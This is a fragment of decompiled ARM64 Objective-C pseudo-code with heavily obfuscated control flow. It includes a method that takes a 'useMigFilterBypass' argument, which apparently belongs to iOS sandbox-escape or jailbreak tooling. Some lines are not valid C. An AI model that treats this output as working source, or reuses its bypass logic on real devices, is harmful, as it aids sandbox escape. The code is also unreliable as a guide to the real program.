    uint64_t t_d67c = sub_1013e5c94(t_d658 + 0x30, @selector(containsObject:), t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd67c */
    uint64_t t_d688 = sub_101418fa4(t_d468, @selector(containsObject:), t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd688 */
    *(uint64_t *)(frame + 0x70) = t_d688;  /* 0x1013dd68c */
    uint64_t t_d698 = sub_1013d77c4(t_d67c, t_d468, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd698 */
    *(uint64_t *)(frame + 0x864) = (t_d688 == 0x0 ? 0 : t_d698);  /* 0x1013dd6a8 */
    goto *(dispatch_101fa5fd0[(t_d688 == 0x0 ? 0 : t_d698)]);  /* table 101fa5fd0, 64 entries; first: 0x1013dd7f4, 0x1013dd89c, 0x1013dd868, 0x1013dda04, 0x1013dd8c8, 0x1013dd910 ... */  /* 0x1013dd6b8 */
    uint64_t t_d6bc = sub_1013bdf3c(t_d698, t_d468, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd6bc */
    uint64_t v0_d6e0 = (t_d6bc != 0x0 ? 0x350 : *(uint32_t *)(0x1020f883c)) & t_d468 + (t_d6bc != 0x0 ? 0x350 : *(uint32_t *)(0x1020f883c)) | t_d468;  /* 0x1013dd6e0 */
    uint64_t t_d6e4 = sub_1013e5c94(v0_d6e0, t_d468, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd6e4 */
    /* 0x1013dd6f4: ccmp x1, #0, #4, ne */
    /* 0x1013dd6fc: ccmp x8, x0, #0, ne */
    *(uint64_t *)(frame + 0x8d4) = (t_d6e4 == 0x0 ? 1 : 0);  /* 0x1013dd704 */
    if ((t_d6e4 == 0x0 ) goto L_1013dda04;  /* 0x1013dd714 */
    goto L_1013dd718;  /* 0x1013dd714 */
    uint64_t t_d718 = sub_1013dec58(t_d6e4, 0x80084710013bcce8, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd718 */
    /* 0x1013dd72c: ccmp w20, w10, #2, ne */
    *(uint64_t *)(frame + 0x7c4) = (t_d718 < 0x0 ? 1 : 0);  /* 0x1013dd738 */
    if ((t_d718 < 0x0 ) goto L_1013dd5cc;  /* 0x1013dd748 */
    goto L_1013dda04;  /* 0x1013dd748 */
    uint64_t t_d74c = sub_1013bdf3c(t_d718, 0x80084710013bcce8, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd74c */
    uint64_t t_d784 = sub_1013e5c94((t_d74c != 0x0 ? 0x350 : *(uint32_t *)(0x1020f883c)) - 0xebcc4687bd1c3d5d + (t_d468 + 0xebcc4687bd1c3d5d), 0x80084710013bcce8, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd784 */
    /* 0x1013dd794: ccmp x1, #0, #4, ne */
    /* 0x1013dd79c: ccmp x8, x0, #0, ne */
    *(uint64_t *)(frame + 0x8a4) = (t_d784 == 0x0 ? 1 : 0);  /* 0x1013dd7a4 */
    if ((t_d784 == 0x0 ) goto L_1013ddac4;  /* 0x1013dd7b4 */
    goto L_1013dd7b8;  /* 0x1013dd7b4 */
    uint64_t t_d7b8 = sub_1013dec58(t_d784, 0x80084710013bcce8, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd7b8 */
    /* 0x1013dd7cc: ccmp w20, w10, #2, ne */
    *(uint64_t *)(frame + 0x7c4) = (t_d7b8 < 0x0 ? 1 : 0);  /* 0x1013dd7d8 */
    if ((t_d7b8 < 0x0 ) goto L_1013dd5cc;  /* 0x1013dd7e8 */
    goto L_1013dda04;  /* 0x1013dd7e8 */
    uint64_t t_d7f0 = sub_101418fa4(t_d468, 0x80084710013bcce8, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd7f0 */
    uint64_t t_d7f4 = sub_1013bdf3c(t_d7f0, 0x80084710013bcce8, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd7f4 */
    uint64_t t_d814 = sub_1013e5c94((t_d7f4 != 0x0 ? 0x350 : *(uint32_t *)(0x1020f883c)) + t_d468, 0x80084710013bcce8, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd814 */
    /* 0x1013dd824: ccmp x1, #0, #4, ne */
    /* 0x1013dd828: mrs x8, nzcv */
    /* 0x1013dd840: msr nzcv, x8 */
    *(uint64_t *)(frame + 0x854) = (t_d814 != 0x0 ? 1 : 0) ^ 0x1 csinc 0 cinc ne + 0x1 & 0x1;  /* 0x1013dd850 */
    goto *(dispatch_101fa5fe0[(t_d814 != 0x0 ? 1 : 0) ^ 0x1 csinc 0 cinc ne + 0x1 & 0x1]);  /* table 101fa5fe0, 64 entries; first: 0x1013dd868, 0x1013dda04, 0x1013dd8c8, 0x1013dd910, 0x1013dda04, 0x1013dd93c ... */  /* 0x1013dd864 */
    uint64_t t_d868 = sub_1013dec58(t_d814, 0x80084710013bcce8, t_d618, 0x0, 0xba, 0xd5);  /* 0x1013dd868 */
    /* 0x1013dd87c: ccmp w20, w10, #2, ne */
    *(uint64_t *)(frame + 0x7c4) = (t_d868 < 0x0 ? 1 : 0);  /* 0x1013dd888 */
    if ((t_d868 < 0x0 ) goto L_1013dd5cc;  /* 0x1013dd898 */
    goto L_1013dda04;  /* 0x1013dd898 */
    id r_d8b0 = [0x101fa2ae0 jF8qR2vL5c:t_cf6c forThread:t_d468 useMigFilterBypass:*(uint32_t *)(frame + 0xe4)];  /* 0x1013dd8b0 */
    *(uint64_t *)(frame + 0x834) = r_d8b0;  /* 0x1013dd8b4 */
    goto *(dispatch_101fa5ff0[r_d8b0]);  /* table 101fa5ff0, 64 entries; first: 0x1013dd8c8, 0x1013dd910, 0x1013dda04, 0x1013dd93c, 0x1013dd9c8, 0x1013dd9d0 ... */  /* 0x1013dd8c4 */
    [0x4008000000000214 stringWithFormat:0x101fa2850];  /* 0x1013dd8e0 */
    uint64_t t_d8e8 = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013dd8e8 */
    id r_d900 = objc_msgSend(0x101fa2ae0, 0x49);  /* 0x1013dd900 */
    _objc_release(t_d8e8);  /* 0x1013dd908 */
    goto L_1013dda04;  /* 0x1013dd90c */
L_1013dd910:;
    uint64_t t_d924 = sub_1013e0ce4(t_d468, 0x200001000000f503, t_d8e8, t_d468, *(uint32_t *)(frame + 0xe4), 0xd5);  /* 0x1013dd924 */
    *(uint64_t *)(frame + 0x824) = t_d924;  /* 0x1013dd928 */
    goto *(dispatch_101fa6000[t_d924]);  /* table 101fa6000, 64 entries; first: 0x1013dda04, 0x1013dd93c, 0x1013dd9c8, 0x1013dd9d0, 0x1013dd598, 0x1013dda04 ... */  /* 0x1013dd938 */
    id r_d964 = objc_msgSend(0x4008000000000213, t_d688);  /* 0x1013dd964 */
    uint64_t t_d96c = (uint64_t)_objc_retainAutoreleasedReturnValue(r_d964);  /* 0x1013dd96c */
    id r_d980 = [t_d67c stringWithFormat:t_d96c];  /* 0x1013dd980 */
    _objc_release(t_d96c);  /* 0x1013dd988 */
    uint64_t t_d990 = sub_1013dfec0(t_d468, @selector(stringWithFormat:), t_d96c, t_d468, *(uint32_t *)(frame + 0xe4), 0xd5);  /* 0x1013dd990 */
    uint64_t t_d99c = sub_1013e0c10(t_d468, t_d990, t_d96c, t_d468, *(uint32_t *)(frame + 0xe4), 0xd5);  /* 0x1013dd99c */
L_1013dd9a4:;
    _usleep(0x3e8);  /* 0x1013dd9a8 */
    *(uint64_t *)(frame + 0x804) = 0x0;  /* 0x1013dd9b4 */
    goto L_1013dd9c8;  /* dispatch[0] */  /* 0x1013dd9c4 */
    goto L_1013dd9a4;  /* 0x1013dd9cc */
L_1013dd9d0:;
    *(uint64_t *)(frame + 0x58) = (*(uint32_t *)(frame + 0x58)) + 0x1;  /* 0x1013dd9d8 */
    *(uint64_t *)(frame + 0x7c4) = (t_d468 == 0x0 ? 1 : 0);  /* 0x1013dd9e8 */
    *(uint64_t *)(frame + 0x48) = 0x1;  /* 0x1013dd9f8 */
    if ((t_d468 == 0x0 ) goto L_1013dda04;  /* 0x1013dda00 */
    goto L_1013ddae8;  /* 0x1013dda00 */
L_1013dda04:;
    _usleep(0xc350);  /* 0x1013dda08 */
    uint64_t v8_da14 = ((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 - 0x10 - 0x30 - 0x10 - 0x10 < 0x4af ? 1 : 0);  /* 0x1013dda14 */
    *(uint64_t *)(frame + 0x7a4) = v8_da14;  /* 0x1013dda18 */
    goto *(dispatch_101fa6060[v8_da14]);  /* table 101fa6060, 64 entries; first: 0x1013dda44, 0x1013dda2c, 0x1013ddb4c, 0x1013ddc3c, 0x1013ddc6c, 0x1013ddea0 ... */  /* 0x1013dda28 */
    goto L_1013dd448;  /* 0x1013dda30 */
L_1013dda34:;
    goto L_1013deae0;  /* 0x1013dda40 */
L_1013dda44:;
    *(uint64_t *)(frame + 0x954) = 0x1;  /* 0x1013dda50 */
    goto L_1013ddae8;  /* dispatch[1] */  /* 0x1013dda64 */
    *(uint64_t *)(frame + 0xb10) = 0x3c;  /* 0x1013dda74 */
    id r_da84 = objc_msgSend(0x4008000000000214, 0x1);  /* 0x1013dda84 */
    uint64_t t_da8c = (uint64_t)_objc_retainAutoreleasedReturnValue(r_da84);  /* 0x1013dda8c */
    id r_daa8 = objc_msgSend(t_d67c, 0x49);  /* 0x1013ddaa8 */
    _objc_release(t_da8c);  /* 0x1013ddab0 */
    goto L_1013deae0;  /* 0x1013ddac0 */
L_1013ddac4:;
    *(uint64_t *)(frame + 0x7c4) = (*(uint32_t *)(frame + 0x58)) + 0x1 & 0x1;  /* 0x1013ddacc */
    goto *(dispatch_101fa6050[(*(uint32_t *)(frame + 0x58)) + 0x1 & 0x1]);  /* table 101fa6050, 64 entries; first: 0x1013dda68, 0x1013ddae8, 0x1013dda44, 0x1013dda2c, 0x1013ddb4c, 0x1013ddc3c ... */  /* 0x1013ddae4 */
    *(uint64_t *)(frame + 0x98) = 0;  /* 0x1013ddae8 */
    *(uint64_t *)(frame + 0x58) = 0;  /* 0x1013ddaec */
    *(uint64_t *)(frame + 0x90) = @selector(jF8qR2vL5c:forThread:useMigFilterBypass:);  /* 0x1013ddaf8 */
    *(uint64_t *)(frame + 0x48) = @selector(addObject:);  /* 0x1013ddb0c */
    *(uint64_t *)(frame + 0x50) = @selector(numberWithUnsignedLongLong:);  /* 0x1013ddb0c */
    *(uint64_t *)(frame + 0x70) = ((*(uint32_t *)(frame + 0x68)) < @selector(numberWithUnsignedLongLong:) ? 1 : 0);  /* 0x1013ddb28 */
    *(uint64_t *)(frame + 0x794) = ((*(uint32_t *)(frame + 0x68)) >= @selector(numberWithUnsignedLongLong:) ? 0 : (t_d468 != 0x0 ? 1 : 0));  /* 0x1013ddb30 */
    uint64_t v9_db38 = dispatch_table_101fa6070[((*(uint32_t *)(frame + 0x68)) >= @selector(numberWithUnsignedLongLong:) ? 0 : (t_d468 != 0x0 ? 1 : 0))];  /* 0x1013ddb38 */
    goto *(v9_db38);  /* unresolved indirect jump */  /* 0x1013ddb48 */
    id r_db5c = [*(uint64_t *)(0x33d + 0xe58) count:t_da8c];  /* 0x1013ddb5c */
    *(uint64_t *)(frame + 0x5c4) = (r_db5c == 0x0 ? 1 : 0);  /* 0x1013ddb68 */
    if ((r_db5c == 0x0 ) goto L_1013dead4;  /* 0x1013ddb78 */
    goto L_1013ddb7c;  /* 0x1013ddb78 */
    *(uint64_t *)(0x102083000 + 0xec8) = 0;  /* 0x1013ddb80 */
    uint64_t t_db94 = sub_1013dff40(*(uint32_t *)(frame + 0xa4), 0x101fa2ae0, *(uint64_t *)(frame + 0x110), *(uint64_t *)(0x33d + 0xe58), *(uint32_t *)(frame + 0xe4), 0xd5);  /* 0x1013ddb94 */
    *(uint64_t *)(frame + 0x5a4) = t_db94;  /* 0x1013ddb98 */
    goto *(dispatch_101fa61e0[t_db94]);  /* table 101fa61e0, 64 entries; first: 0x1013ddbac, 0x1013de1a4, 0x1013ddc00, 0x1013de760, 0x1013de754, 0x1013de680 ... */  /* 0x1013ddba8 */
    /* 0x1013ddbac: movi v0.2d, #0000000000000000 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0x20) = q0;  /* 0x1013ddbb0 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0x28) = q0;  /* 0x1013ddbb0 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40) = q0;  /* 0x1013ddbb4 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0x8) = q0;  /* 0x1013ddbb4 */
    _objc_retain(0x33d);  /* 0x1013ddbc4 */
    *(uint64_t *)(frame + 0x110) = @selector(countByEnumeratingWithState:objects:count:);  /* 0x1013ddbd0 */
    id r_dbe0 = [0 countByEnumeratingWithState:(frame + 0x0) - 0x160 - 0x40 objects:(frame + 0x0) - 0x160 - 0x40 - 0x80 count:0x10];  /* 0x1013ddbe0 */
    *(uint64_t *)(frame + 0x594) = (r_dbe0 == 0x0 ? 1 : 0);  /* 0x1013ddbec */
    if ((r_dbe0 == 0x0 ) goto L_1013de760;  /* 0x1013ddbfc */
    goto L_1013ddc00;  /* 0x1013ddbfc */
    *(uint64_t *)(frame + 0x564) = ((*(uint64_t *)(*(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0x10))) == t_d468 ? 1 : 0);  /* 0x1013ddc28 */
    if (((*(uint64_t *)(*(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0x10))) == t_d468 ) goto L_1013de680;  /* 0x1013ddc38 */
    goto L_1013de754;  /* 0x1013ddc38 */
L_1013ddc3c:;
    uint64_t v8_dc40 = ((*(uint32_t *)(frame + 0x68)) < @selector(numberWithUnsignedLongLong:) ? 1 : 0) & (dispatch_table_101fa6200[((*(uint64_t *)(*(uint64_t *)((frame + 0x0) - 0x160 - 0x40 + 0x10))) == t_d468 ? 1 : 0)]);  /* 0x1013ddc40 */
    *(uint64_t *)(frame + 0x80) = v8_dc40;  /* 0x1013ddc44 */
L_1013ddc48:;
    uint64_t t_dc4c = sub_101418f00(r_dbe0, @selector(countByEnumeratingWithState:objects:count:), (frame + 0x0) - 0x160 - 0x40, (frame + 0x0) - 0x160 - 0x40 - 0x80, 0x10, 0xd5);  /* 0x1013ddc4c */
    *(uint64_t *)(frame + 0x764) = (t_dc4c == 0x0 ? 1 : 0);  /* 0x1013ddc58 */
    if ((t_dc4c == 0x0 ) goto L_1013ddea0;  /* 0x1013ddc68 */
    goto L_1013ddc6c;  /* 0x1013ddc68 */
    *(uint64_t *)(frame + 0x734) = (t_dc4c == 0x80084710013bcce8 ? 1 : 0);  /* 0x1013ddc7c */
    if ((t_dc4c == 0x80084710013bcce8 ) goto L_1013ddc90;  /* 0x1013ddc8c */
    goto L_1013ddecc;  /* 0x1013ddc8c */
    uint64_t t_dc98 = sub_101418fa4(r_dbe0, @selector(countByEnumeratingWithState:objects:count:), (frame + 0x0) - 0x160 - 0x40, (frame + 0x0) - 0x160 - 0x40 - 0x80, 0x10, 0xd5);  /* 0x1013ddc98 */
    uint64_t t_dca0 = sub_1013dfec0(r_dbe0, @selector(countByEnumeratingWithState:objects:count:), (frame + 0x0) - 0x160 - 0x40, (frame + 0x0) - 0x160 - 0x40 - 0x80, 0x10, 0xd5);  /* 0x1013ddca0 */
    *(uint64_t *)(frame + 0x724) = (t_dca0 == 0x0 ? 1 : 0);  /* 0x1013ddcac */
    if ((t_dca0 == 0x0 ) goto L_1013ddcd0;  /* 0x1013ddcbc */
    goto L_1013ddcc0;  /* 0x1013ddcbc */
    uint64_t t_dcc4 = sub_1013e5c94(t_dca0 + 0x30, @selector(countByEnumeratingWithState:objects:count:), (frame + 0x0) - 0x160 - 0x40, (frame + 0x0) - 0x160 - 0x40 - 0x80, 0x10, 0xd5);  /* 0x1013ddcc4 */
    uint64_t t_dccc = sub_1013d77c4(t_dcc4, r_dbe0, (frame + 0x0) - 0x160 - 0x40, (frame + 0x0) - 0x160 - 0x40 - 0x80, 0x10, 0xd5);  /* 0x1013ddccc */
    id r_dce4 = [0x101fa2ae0 jF8qR2vL5c:*(uint32_t *)(frame + 0xa4) forThread:r_dbe0 useMigFilterBypass:0x33d];  /* 0x1013ddce4 */
    *(uint64_t *)(frame + 0x704) = r_dce4;  /* 0x1013ddce8 */
    goto *(dispatch_101fa60c0[r_dce4]);  /* table 101fa60c0, 64 entries; first: 0x1013ddcfc, 0x1013ddda4, 0x1013ddd1c, 0x1013ddb4c, 0x1013ddd84, 0x1013ddb4c ... */  /* 0x1013ddcf8 */
    *(uint64_t *)(frame + 0x6f4) = ((*(uint32_t *)(frame + 0x68)) > 0x0 ? 1 : 0);  /* 0x1013ddd08 */
    if (((*(uint32_t *)(frame + 0x68)) > 0x0 ) goto L_1013ddb4c;  /* 0x1013ddd18 */
    goto L_1013ddd1c;  /* 0x1013ddd18 */
    uint64_t t_dd1c = sub_1013bdf3c(r_dce4, @selector(jF8qR2vL5c:forThread:useMigFilterBypass:), *(uint32_t *)(frame + 0xa4), r_dbe0, 0x33d, 0xd5);  /* 0x1013ddd1c */
    uint64_t v0_dd40 = (t_dd1c != 0x0 ? 0x350 : *(uint32_t *)(0x1020f883c)) ^ r_dbe0 + (t_dd1c != 0x0 ? 0x350 : *(uint32_t *)(0x1020f883c)) & r_dbe0;  /* 0x1013ddd40 */
    uint64_t t_dd44 = sub_1013e5c94(v0_dd40, @selector(jF8qR2vL5c:forThread:useMigFilterBypass:), *(uint32_t *)(frame + 0xa4), r_dbe0, 0x33d, 0xd5);  /* 0x1013ddd44 */
    /* 0x1013ddd54: ccmp x1, #0, #4, ne */
    /* 0x1013ddd68: ccmp x8, x0, #0, ne */
    *(uint64_t *)(frame + 0x6e4) = (t_dd44 == 0x0 ? 1 : 0);  /* 0x1013ddd70 */
    if ((t_dd44 == 0x0 ) goto L_1013ddb4c;  /* 0x1013ddd80 */
    goto L_1013ddd84;  /* 0x1013ddd80 */
    uint64_t t_dd84 = sub_1013dec58(t_dd44, 0x80084710013bcce8, *(uint32_t *)(frame + 0xa4), r_dbe0, 0x33d, 0xd5);  /* 0x1013ddd84 */
    *(uint64_t *)(frame + 0x6d4) = (t_dd84 == 0x0 ? 1 : 0);  /* 0x1013ddd90 */
    if ((t_dd84 == 0x0 ) goto L_1013ddb4c;  /* 0x1013ddda0 */
    goto L_1013dde60;  /* 0x1013ddda0 */
    uint64_t t_ddb4 = sub_1013e0ce4(r_dbe0, 0x200001000000f503, *(uint32_t *)(frame + 0xa4), r_dbe0, 0x33d, 0xd5);  /* 0x1013dddb4 */
    *(uint64_t *)(frame + 0x6c4) = t_ddb4;  /* 0x1013dddb8 */
    goto *(dispatch_101fa6100[t_ddb4]);  /* table 101fa6100, 64 entries; first: 0x1013dddcc, 0x1013ddf60, 0x1013dddec, 0x1013ddb4c, 0x1013dde40, 0x1013ddb4c ... */  /* 0x1013dddc8 */
    *(uint64_t *)(frame + 0x6b4) = ((*(uint32_t *)(frame + 0x68)) > 0x0 ? 1 : 0);  /* 0x1013dddd8 */
    if (((*(uint32_t *)(frame + 0x68)) > 0x0 ) goto L_1013ddb4c;  /* 0x1013ddde8 */
    goto L_1013dddec;  /* 0x1013ddde8 */
    uint64_t t_ddec = sub_1013bdf3c(t_ddb4, 0x200001000000f503, *(uint32_t *)(frame + 0xa4), r_dbe0, 0x33d, 0xd5);  /* 0x1013dddec */
    uint64_t t_de0c = sub_1013e5c94(r_dbe0 + (t_ddec != 0x0 ? 0x350 : *(uint32_t *)(0x1020f883c)), 0x200001000000f503, *(uint32_t *)(frame + 0xa4), r_dbe0, 0x33d, 0xd5);  /* 0x1013dde0c */
    /* 0x1013dde1c: ccmp x1, #0, #4, ne */
    /* 0x1013dde24: ccmp x8, x0, #0, ne */
    *(uint64_t *)(frame + 0x6a4) = (t_de0c == 0x0 ? 1 : 0);  /* 0x1013dde2c */
    if ((t_de0c == 0x0 ) goto L_1013ddb4c;  /* 0x1013dde3c */
    goto L_1013dde40;  /* 0x1013dde3c */
    uint64_t t_de40 = sub_1013dec58(t_de0c, 0x80084710013bcce8, *(uint32_t *)(frame + 0xa4), r_dbe0, 0x33d, 0xd5);  /* 0x1013dde40 */
    *(uint64_t *)(frame + 0x694) = (t_de40 == 0x0 ? 1 : 0);  /* 0x1013dde4c */
    if ((t_de40 == 0x0 ) goto L_1013ddb4c;  /* 0x1013dde5c */
    goto L_1013dde60;  /* 0x1013dde5c */
    *(uint64_t *)(frame + 0x5d4) = v8_dc40 & 0x1;  /* 0x1013dde74 */
    goto *(dispatch_101fa61c0[v8_dc40 & 0x1]);  /* table 101fa61c0, 64 entries; first: 0x1013ddb4c, 0x1013dde88, 0x1013ddb7c, 0x1013dead4, 0x1013ddbac, 0x1013de1a4 ... */  /* 0x1013dde84 */
    *(uint64_t *)(frame + 0x98) = 0x1;  /* 0x1013dde98 */
    goto L_1013ddc48;  /* 0x1013dde9c */
L_1013ddea0:;
    *(uint64_t *)(frame + 0x754) = 0x1;  /* 0x1013ddeac */
    goto L_1013ddec0;  /* dispatch[1] */  /* 0x1013ddebc */
    goto L_1013ddeec;  /* 0x1013ddec8 */
L_1013ddecc:;
    *(uint64_t *)(frame + 0x654) = 0x1;  /* 0x1013dded8 */
    goto L_1013ddeec;  /* dispatch[1] */  /* 0x1013ddee8 */
L_1013ddeec:;
    uint64_t t_defc = sub_1013e5c94(0x80084710013bccf8, 0x80084710013bcce8, *(uint32_t *)(frame + 0xa4), r_dbe0, 0x33d, 0xd5);  /* 0x1013ddefc */
    uint64_t t_df08 = sub_1013dec58(t_defc, 0x80084710013bcce8, *(uint32_t *)(frame + 0xa4), r_dbe0, 0x33d, 0xd5);  /* 0x1013ddf08 */
    *(uint64_t *)(frame + 0x644) = (t_df08 != 0x0 ? 1 : 0) & ((*(uint32_t *)(frame + 0x68)) < @selector(numberWithUnsignedLongLong:) ? 1 : 0);  /* 0x1013ddf28 */
    uint64_t v8_df30 = dispatch_table_101fa6160[(t_df08 != 0x0 ? 1 : 0) & ((*(uint32_t *)(frame + 0x68)) < @selector(numberWithUnsignedLongLong:) ? 1 : 0)];  /* 0x1013ddf30 */
    goto *(v8_df30);  /* unresolved indirect jump */  /* 0x1013ddf3c */
    *(uint64_t *)(frame + 0x58) = 0;  /* 0x1013ddf40 */
    *(uint64_t *)(frame + 0x98) = 0x1;  /* 0x1013ddf54 */
    goto L_1013ddc3c;  /* 0x1013ddf5c */
L_1013ddf60:;
    id r_df7c = [0x4008000000000213 numberWithUnsignedLongLong:r_dbe0];  /* 0x1013ddf7c */
    uint64_t t_df84 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_df7c);  /* 0x1013ddf84 */
    id r_df98 = [r_dbe0 - 0x1 addObject:t_df84];  /* 0x1013ddf98 */
    _objc_release(t_df84);  /* 0x1013ddfa0 */
    uint64_t t_dfa8 = sub_1013dfec0(r_dbe0, @selector(addObject:), t_df84, r_dbe0, 0x33d, 0xd5);  /* 0x1013ddfa8 */
    uint64_t t_dfb4 = sub_1013e0c10(r_dbe0, t_dfa8, t_df84, r_dbe0, 0x33d, 0xd5);  /* 0x1013ddfb4 */
L_1013ddfc0:;
    _usleep(0x3e8);  /* 0x1013ddfc4 */
    *(uint64_t *)(frame + 0x674) = 0x0;  /* 0x1013ddfd0 */
    goto L_1013ddfe4;  /* dispatch[0] */  /* 0x1013ddfe0 */
    goto L_1013ddfc0;  /* 0x1013ddfec */
L_1013ddff0:;
    *(uint64_t *)(frame + 0x68) = (*(uint32_t *)(frame + 0x68)) + 0x1;  /* 0x1013ddff8 */
    *(uint64_t *)(frame + 0x58) = 0x1;  /* 0x1013de00c */
L_1013de010:;
    uint64_t t_e010 = sub_1013bdf3c(0, t_dfa8, t_df84, r_dbe0, 0x33d, 0xd5);  /* 0x1013de010 */
    uint64_t t_e030 = sub_1013e5c94(r_dbe0 + (t_e010 != 0x0 ? 0x350 : *(uint32_t *)(0x1020f883c)), t_dfa8, t_df84, r_dbe0, 0x33d, 0xd5);  /* 0x1013de030 */
    *(uint64_t *)(frame + 0x634) = (t_e030 == 0x0 ? 1 : 0);  /* 0x1013de03c */
    if ((t_e030 == 0x0 ) goto L_1013de10c;  /* 0x1013de04c */
    goto L_1013de050;  /* 0x1013de04c */
    *(uint64_t *)(frame + 0x5f4) = (0x1 csinc 0) & (0x1 ^ (0x80084710013bccf8 == t_e030 ? 1 : 0)) ^ 0x1;  /* 0x1013de088 */
    goto *(dispatch_101fa61a0[(0x1 csinc 0) & (0x1 ^ (0x80084710013bccf8 == t_e030 ? 1 : 0)) ^ 0x1]);  /* table 101fa61a0, 64 entries; first: 0x1013de0a0, 0x1013ddb4c, 0x1013de0c0, 0x1013ddb4c, 0x1013ddb4c, 0x1013dde88 ... */  /* 0x1013de09c */
    uint64_t t_e0a0 = sub_1013dec58(t_e030, 0x80084710013bcce8, t_df84, r_dbe0, 0x33d, 0xd5);  /* 0x1013de0a0 */
    *(uint64_t *)(frame + 0x5e4) = (t_e0a0 == 0x0 ? 1 : 0);  /* 0x1013de0ac */
    if ((t_e0a0 == 0x0 ) goto L_1013ddb4c;  /* 0x1013de0bc */
    goto L_1013de0c0;  /* 0x1013de0bc */
    *(uint64_t *)(frame + 0x70) = ((*(uint32_t *)(frame + 0x68)) + 0x1 < @selector(numberWithUnsignedLongLong:) ? 1 : 0);  /* 0x1013de0dc */
    *(uint64_t *)(frame + 0x604) = (t_e0a0 == 0x0 ? 0 : ((*(uint32_t *)(frame + 0x68)) + 0x1 < @selector(numberWithUnsignedLongLong:) ? 1 : 0));  /* 0x1013de0f8 */
    uint64_t v9_e100 = dispatch_table_101fa6190[(t_e0a0 == 0x0 ? 0 : ((*(uint32_t *)(frame + 0x68)) + 0x1 < @selector(numberWithUnsignedLongLong:) ? 1 : 0))];  /* 0x1013de100 */
    goto *(v9_e100);  /* unresolved indirect jump */  /* 0x1013de108 */
    *(uint64_t *)(frame + 0x624) = 0x0;  /* 0x1013de118 */
    goto L_1013ddb4c;  /* dispatch[0] */  /* 0x1013de128 */
    uint64_t t_e138 = sub_1013e5c94((*(uint64_t *)(0x33d + 0x8)) + 0x58, 0x80084710013bcce8, t_df84, r_dbe0, 0x33d, 0xd5);  /* 0x1013de138 */
    uint64_t t_e144 = sub_1013dec58(t_e138, *(uint64_t *)(0x33d + 0x8), t_df84, r_dbe0, 0x33d, 0xd5);  /* 0x1013de144 */
    *(uint64_t *)(frame + 0x58) = 0x0;  /* 0x1013de164 */
    *(uint64_t *)(frame + 0x70) = ((*(uint32_t *)(frame + 0x68)) + 0x1 < @selector(numberWithUnsignedLongLong:) ? 1 : 0);  /* 0x1013de170 */
    *(uint64_t *)(frame + 0x98) = 0x2;  /* 0x1013de180 */
    *(uint64_t *)(frame + 0x604) = (t_e144 == 0x0 ? 0 : ((*(uint32_t *)(frame + 0x68)) + 0x1 < @selector(numberWithUnsignedLongLong:) ? 1 : 0));  /* 0x1013de18c */
    uint64_t v9_e194 = dispatch_table_101fa6190[(t_e144 == 0x0 ? 0 : ((*(uint32_t *)(frame + 0x68)) + 0x1 < @selector(numberWithUnsignedLongLong:) ? 1 : 0))];  /* 0x1013de194 */
    goto *(v9_e194);  /* unresolved indirect jump */  /* 0x1013de19c */
    goto L_1013de010;  /* 0x1013de1a0 */
L_1013de1a4:;
    *(uint64_t *)(frame + 0x514) = ((*(uint64_t *)(0x1 + 0xec8)) == 0x0 ? 1 : 0);  /* 0x1013de1b0 */
    if (((*(uint64_t *)(0x1 + 0xec8)) == 0x0 ) goto L_1013de260;  /* 0x1013de1c0 */
    goto L_1013de1c4;  /* 0x1013de1c0 */
    /* 0x1013de1c4: movi v0.2d, #0000000000000000 */
    *(uint64_t *)(0x33d + 0x20) = q0;  /* 0x1013de1cc */
    *(uint64_t *)(0x33d + 0x28) = q0;  /* 0x1013de1cc */
    *(uint64_t *)(0x33d) = q0;  /* 0x1013de1d0 */
    *(uint64_t *)(0x33d + 0x8) = q0;  /* 0x1013de1d0 */
    uint64_t t_e1dc = (uint64_t)_objc_retain(0x8008f149013caa98);  /* 0x1013de1dc */
    *(uint64_t *)(frame + 0x80) = t_e1dc;  /* 0x1013de1e8 */
    *(uint64_t *)(frame + 0x98) = @selector(countByEnumeratingWithState:objects:count:);  /* 0x1013de1ec */
    id r_e1fc = [t_e1dc countByEnumeratingWithState:0x33d objects:(frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 count:0x10];  /* 0x1013de1fc */
    *(uint64_t *)(frame + 0x4f4) = (r_e1fc == 0x0 ? 1 : 0);  /* 0x1013de208 */
    if ((r_e1fc == 0x0 ) goto L_1013de360;  /* 0x1013de218 */
    goto L_1013de21c;  /* 0x1013de218 */
    *(uint64_t *)(frame + 0x4c4) = ((*(uint64_t *)(*(uint64_t *)(0x1 + 0x10))) == r_dbe0 ? 1 : 0);  /* 0x1013de248 */
    if (((*(uint64_t *)(*(uint64_t *)(0x1 + 0x10))) == r_dbe0 ) goto L_1013de274;  /* 0x1013de25c */
    goto L_1013de354;  /* 0x1013de25c */
    *(uint64_t *)(frame + 0x98) = @selector(countByEnumeratingWithState:objects:count:);  /* 0x1013de268 */
    goto L_1013de3ac;  /* 0x1013de26c */
L_1013de270:;
    ___stack_chk_fail(r_e1fc, @selector(countByEnumeratingWithState:objects:count:), 0x33d);  /* 0x1013de270 */
L_1013de274:;
    id r_e280 = objc_msgSend(*(uint64_t *)((*(uint64_t *)(0x1 + 0x8)) + 0x0), (frame + 0x0) - 0x160 - 0x40 - 0x80);  /* 0x1013de280 */
